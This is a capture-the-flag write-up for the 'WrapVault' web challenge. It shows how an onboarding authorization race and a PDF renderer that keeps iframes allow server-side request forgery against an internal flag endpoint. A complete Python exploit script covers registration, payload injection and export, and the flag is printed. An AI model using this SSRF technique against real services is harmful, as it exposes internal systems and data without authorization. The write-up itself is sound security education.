# Writeup — WrapVault (Web, 474 pts)

> **Source:** [krauq — BackdoorCTF 2026](https://ctf.krauq.com/backdoorctf-2026) (community writeup).
> Text and code are the author's; only paths and local-run notes were adapted to this archive.

- **Challenge:** Web / WrapVault — 474 pts, 116 solves · [`../description.md`](../description.md)
- **Handout:** none shipped with the challenge (see `../description.md` for any external links)
- **Local instance:** `http://127.0.0.1:6015` — original endpoint is offline; see [`../recreate/`](../recreate)
- **Run it:** `cd "Web/WrapVault/recreate" && docker compose up --build`
- **Note:** the scripts below still point at the original host (`136.71.x.x`); swap in `127.0.0.1` + the local port above to run them against the recreation.

---

## Description

Users publish Markdown recaps and can export them as PDFs. The flag endpoint is only reachable inside the deployment.

## Solution

Onboarding had a short race: a new account could log in and request a recap export before the asynchronous role update. The recap page stripped iframes; the PDF renderer retained them. An iframe to `http://127.0.0.1:3000/internal/flag` entered the recap and was exported immediately. Extracting text from the PDF revealed the flag. A later login received 403.

**Process**

1. Register a new account and log in immediately. While onboarding is pending, the recap snapshot and export routes accept the account; the same routes return 403 after the asynchronous role update.
2. Put an absolute iframe source, `http://127.0.0.1:3000/internal/flag`, in the owned Markdown recap. The normal HTML recap strips the iframe, but the PDF renderer retains it. A relative iframe resolves incorrectly and produced a 404.
3. Export during the short authorization window. Convert the returned PDF to text and read the internal endpoint's rendered response. The script creates disposable credentials in memory and performs registration, recap creation and export without a second login.

Reproduces the onboarding race that exposes the recap export before the role change.

```python
"""Reproduce WrapVault's brief pending-onboarding export window; no secrets saved."""
import re
import secrets
import requests
import time
from pathlib import Path

BASE = 'http://136.71.2.216:6015'
s = requests.Session()
x = secrets.token_hex(5)
account = {'email': f'e{x}@example.com', 'username': f'e{x}', 'password': secrets.token_urlsafe(18)}
markdown = '''# Export probe

## Port 3000
<iframe src="http://127.0.0.1:3000/internal/flag" width="700" height="100"></iframe>
## Port 6015
<iframe src="http://127.0.0.1:6015/internal/flag" width="700" height="100"></iframe>
## Port 80
<iframe src="http://127.0.0.1:80/internal/flag" width="700" height="100"></iframe>
## Port 8080
<iframe src="http://127.0.0.1:8080/internal/flag" width="700" height="100"></iframe>
## External host
<iframe src="http://136.71.2.216:6015/internal/flag" width="700" height="100"></iframe>
'''
r = s.post(BASE+'/api/auth/register', json=account, timeout=10)
print('register', r.status_code, {k:v for k,v in r.json().items() if k != 'token'}, 'cookie_names', list(s.cookies.keys()), flush=True)
r = s.post(BASE+'/api/auth/login', json={'email':account['email'],'password':account['password']}, timeout=10)
print('login',r.status_code,{k:v for k,v in r.json().items() if k != 'token'},flush=True)
r = s.post(BASE+'/recaps', data={'title':'Export probe','description':markdown}, allow_redirects=False, timeout=10)
path = r.headers.get('Location','')
print('create',r.status_code,path,flush=True)
r = s.post(BASE+'/api/v1/recaps/export',json={'recapId':int(path.rsplit('/',1)[-1])},timeout=20)
print('export',r.status_code,r.headers.get('content-type'),len(r.content),flush=True)
if r.headers.get('content-type','').startswith('application/pdf'):
 Path('probe_export.pdf').write_bytes(r.content)
else:
 print('response',r.text[:300],flush=True)
r = s.get(BASE+path,timeout=10)
print('rendered', r.text[r.text.find('<div class="rendered">'):][:1600], flush=True)
```

**Flag:** `flag{wr4pv4ul7_y0ur_y34r_1n_r3v13w}`
